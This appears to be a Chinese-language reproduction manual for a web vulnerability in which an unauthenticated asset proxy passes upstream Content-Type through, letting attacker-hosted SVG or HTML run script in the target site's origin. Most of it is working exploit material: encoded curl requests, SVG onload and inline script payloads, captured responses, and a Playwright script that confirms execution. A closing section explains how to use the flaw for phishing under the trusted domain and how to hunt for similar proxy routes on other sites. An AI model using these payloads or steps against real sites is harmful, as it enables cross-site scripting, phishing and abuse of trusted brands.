# 资源代理 Content-Type 原样透传 → 受信主域同源脚本执行（复现手册）

## 0. 结论与定位
- 入口：`https://<target>/img-original/<URL-encoded 远程 URL>`、`https://<target>/asset-cache/<URL-encoded 远程 URL>`
- 认证：无（不需要 Cookie / Token / 任何头）
- 根因：代理把上游的 **状态码 / Content-Type / 正文** 原样回传，不做安全降级，也不补安全头：
  - 无 `Content-Security-Policy`（全站仅 `frame-ancestors` 之类的点击劫持策略，无 `script-src`）
  - 无 `X-Content-Type-Options: nosniff`
  - 无 `Content-Disposition: attachment`
  - 仍带 `Access-Control-Allow-Origin: *`
- 后果：攻击者可控的公网内容以 **目标站 origin** 被浏览器解析 → 同源脚本执行（SVG `onload` / HTML `<script>`）。
- 与同站「开放 URL 代理」条目（id=583）的关系：同入口不同利用点。583 证明"能抓任意外链 + ACAO * + 长缓存"，本条证明"抓回来的内容会按上游 Content-Type 在当前域下执行"。两条可同时引用，不互相替代。

## 1. 前置条件
1. 目标可达，两个路由无需认证。
2. 远端 URL 必须整体 URL-encode（`urllib.parse.quote(remote, safe='')`），冒号/斜杠都要编码，否则路由截断或 400。
3. 需要至少一个由攻击者可控/可影响的公网地址：
   - 返回 `image/svg+xml` 且正文含 `onload` 的 SVG（任意静态托管：jsDelivr/GitHub Pages/对象存储）；
   - 或返回 `text/html` 且正文含 `<script>` 的页面（可用回显型服务临时造，如 postman-echo `/response-headers`）。
4. 受害者需**顶层访问**该代理 URL（点链接、跳转、iframe/object 嵌入均可）；单纯 `<img src=...>` 引用 SVG 不会执行脚本。

## 2. 向量 A：SVG（image/svg+xml）

```bash
curl -sS --noproxy '*' -D - \
  'https://<target>/img-original/https%3A%2F%2Fcdn.jsdelivr.net%2Fgh%2Fpranav77%2Fxss-using-SVG-file%40master%2Fxss-xml-svg-font-example-poc.svg'
```

实测响应（2026-11-09 23:07 UTC 复验）：

```
HTTP/2 200
content-type: image/svg+xml
access-control-allow-origin: *
cache-control: public, s-maxage=31536000, max-age=604800, immutable
access-control-allow-methods: GET, HEAD, OPTIONS
x-cache: MISS

<?xml version="1.0" standalone="no"?><!DOCTYPE svg ...>
<svg onload="alert(1)" xmlns="http://www.w3.org/2000/svg">...</svg>
```

判据：
- 200 且 `content-type: image/svg+xml`；
- 正文 `onload` 原样保留（代理不改写、不转义）；
- 上述三条安全头（CSP / XCTO / Content-Disposition）**均不出现**；
- 上游 jsDelivr 自身是带 `X-Content-Type-Options: nosniff` 的，代理**没有**把它镜像过来 —— 这是"不降级"的直接证据。

## 3. 向量 B：text/html + 内联 script

构造远端 URL（这里用 postman-echo 回显任意响应头，`x` 的值会被原样写进 JSON 正文）：

```
remote = https://postman-echo.com/response-headers?Content-Type=text/html&x=<script>document.title='pwn-'+document.domain;</script>
```

注意两层编码：`remote` 整体 encode 一次作为路径，`<`/`'` 等字符在 `remote` 自身 query 里要先按 `%XX` 写好，再整体 encode 变成 `%25XX`。

```bash
curl -sS --noproxy '*' -D - \
  'https://<target>/asset-cache/https%3A%2F%2Fpostman-echo.com%2Fresponse-headers%3FContent-Type%3Dtext%2Fhtml%26x%3D%253Cscript%253Edocument.title%253D%2527pwn-%2527%252Bdocument.domain%253B%253C%252Fscript%253E'
```

实测响应：

```
HTTP/2 200
content-type: text/html; charset=utf-8
content-length: 93
access-control-allow-origin: *
cache-control: public, s-maxage=31536000, max-age=604800, immutable

{"Content-Type":"text/html","x":"<script>document.title='kb-enc-'+document.domain;</script>"}
```

判据：`content-type: text/html`（没被降成 text/plain / attachment）+ 正文尖括号原样。浏览器把这段当 HTML 解析，`{"..."` 是文本节点，`<script>` 正常执行。

失败常见原因：远端 JSON 序列化会转义 `"`，所以 payload 一律用单引号；若上游返回 `application/json` 则浏览器不执行 `<script>`，需先让上游把 Content-Type 改成 `text/html`（`/response-headers` 正是干这个的）。

## 4. 闭环验证（真浏览器，必做）

curl 只能证明"头没降级"，必须用浏览器证明"在目标 origin 下真的执行"：

```python
from playwright.sync_api import sync_playwright

T = 'https://<target>'
URLS = {
    'svg': T + '/img-original/' + quote(SVG_REMOTE, safe=''),
    'html': T + '/asset-cache/' + quote(HTML_REMOTE, safe=''),
}
with sync_playwright() as p:
    b = p.chromium.launch(headless=True, args=['--no-sandbox'])
    for name, u in URLS.items():
        pg = b.new_page()
        dialogs = []
        pg.on('dialog', lambda d: (dialogs.append(d.message), d.dismiss()))
        pg.goto(u, wait_until='load')
        print(name,
              'origin=', pg.evaluate('location.origin'),
              'ct=', pg.evaluate('document.contentType'),
              'title=', pg.title(),
              'dialogs=', dialogs)
    b.close()
```

期望（2026-11-09 22:57–23:02 UTC 实测）：
```
svg  origin=https://<target> ct=image/svg+xml dialogs=["1"]
html origin=https://<target> title="pwn-<target>" body[data-pwn]="1"
```

必须核对 `location.origin` 是目标域 —— 若是 `null`/上游域，说明只是被跳转或跨源，不成立。

## 5. 判据汇总
| 项 | 成立 | 不成立 |
|---|---|---|
| Content-Type | 与上游一致（image/svg+xml / text/html） | 被降级为 text/plain、application/octet-stream、或加 attachment |
| 安全头 | 无 CSP(script-src) / 无 XCTO / 无 Content-Disposition | 任一存在并按预期拦截 |
| 正文 | `<svg onload>` / `<script>` 原样 | 被转义成 `&lt;` 或注释掉 |
| 执行 | 浏览器在目标 origin 触发 dialog / title 变化 | 只有 200 无执行；或执行在别的域 |
| 上下文 | 顶层导航 / iframe / object | 仅 `<img>`（SVG 不跑） |

## 6. 影响面（怎么用）
- **以受信品牌域托管钓鱼页 / 伪造公告**：链接形如 `https://<target>/asset-cache/<encoded>`，域名、证书、甚至 CDN 缓存头都是"正规"的。
- **同源脚本执行**：配合 `ACAO: *` 与一年 immutable 缓存，可让恶意内容按 URL 长期固定，且任意站点 JS 可跨域读取代理回来的内容。
- **横向**：同一类"资源代理 + 原样透传 Content-Type"的实现在其他站点上复用 —— 只要见到 `/img-original/`、`/asset-cache/`、`/proxy?url=`、`/image?src=` 这类形如 `<prefix>/<URL>` 的路由，先按 §2/§3 看头。

## 7. 边界与不做的事
- 本条**不**主张内网 SSRF（回环被 403 拦，见 id=583 的负面判据）。
- 未对第三方站点发起验证；SVG/HTML 源均用公网公共托管。
- 若要升级为"必中"钓鱼，需控制远端内容与路径（可长期不变），本条只证明机制与执行闭环。
